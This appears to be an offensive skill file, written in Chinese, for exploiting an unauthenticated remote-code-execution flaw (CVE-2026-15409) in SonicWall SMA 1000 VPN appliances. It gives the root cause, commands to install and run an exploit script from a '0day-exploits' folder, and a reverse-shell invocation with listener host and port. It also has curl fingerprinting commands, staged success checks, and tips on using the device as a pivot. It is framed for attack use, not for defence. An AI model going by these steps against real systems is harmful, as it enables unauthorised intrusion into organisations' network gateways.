---
name: sonicwall-sma-erlang-rce-2026
aliases: ["Erlang那个洞怎么打", "SMA1000打命令执行", "SSLVPN网关能直接打吗", "远程命令执行怎么弹shell", "防火墙设备版本有没有洞"]
description: "Use when 打 SonicWall SMA 1000（Erlang RCE）。"
version: 1.0.0
tags: [sonicwall, sma, sma-1000, sma-1000-series, ssl-vpn, erlang, erlang-distribution, etf, external-term-format, websocket, websocket-proxy, couchdb, cve-2026-15409, 15409, rce, unauth, preauth, appliance, vpn-appliance, web-proxy]
---

# SonicWall SMA 1000 Erlang RCE（CVE-2026-15409）

```
未认证 RCE，走 WebSocket 代理隧道 Erlang distribution protocol
影响：SonicWall SMA 1000 系列（SSL VPN 设备）
```

## 根因

```
SMA 1000 的 Web 界面带一个 WebSocket 代理
→ 该代理把外部 WebSocket 帧转发到内部服务
→ 内部 Erlang 节点（CouchDB / Erlang distribution）监听
→ 代理未做协议/目标限制
→ 外部用 ETF（External Term Format）直接与 Erlang 节点对话
→ Erlang distribution 本身无认证 → 任意模块加载 → RCE
```

## 打

```bash
cd TGSEC-Qtzuu/domains/0day-exploits/gh-2026-batch2/Ch4120N_CVE-2026-15409
cat README.md | head -80
pip install -r requirements.txt
python3 cve-2026-15409.py --help
```

```bash
# 典型调用
python3 cve-2026-15409.py -t https://TARGET --lhost 10.0.0.5 --lport 4444
# 或（按 README 实际参数）
python3 cve-2026-15409.py -u https://TARGET -c "id"
```

## 判据

```bash
# 指纹：SMA 登录页
curl -sk https://TARGET/ | grep -oiE 'sonicwall|SMA[0-9]{3,4}|sonicwall.sma'
curl -sk -o /dev/null -w '%{http_code}\n' https://TARGET/cgi-bin/welcome
# WebSocket 面
curl -skI https://TARGET/ --http1.1 | grep -iE 'upgrade|websocket'
```

```
L1  登录页带 SonicWall / SMA 字样        → 目标对
L2  WebSocket 代理端口可连              → 入口在
L3  发 ETF 帧收到 Erlang 应答            → 内网 Erlang 可达
L4  模块加载成功                        → RCE
```

## 坑

- **SMA 1000 和 SMA 100 是不同架构**（100 走 Linux 栈，1000 走 Erlang/CouchDB），CVE 不互套。
- Erlang distribution 的 cookie 是另一个门槛：有 cookie 直接 `rpc:call`。
- WebSocket 代理路径在不同固件版本上不同，先扫 `/`、`/ws`、`/api/ws`。
- 设备常前置在 VPN 入口，目标可能就是你的跳板。

## 同族（边缘 VPN 设备）

```
`enterprise-vpn-attack`  —— GlobalProtect / Check Point / Citrix / Fortinet
`fortinet-2026-fleet`    —— FortiMail / FortiManager
`cisco-networking-cve-pack-2026`
```

## 关联

`enterprise-vpn-attack`、`network-device-rce-pack-2026`、`nginx-ui-preauth-takeover`。
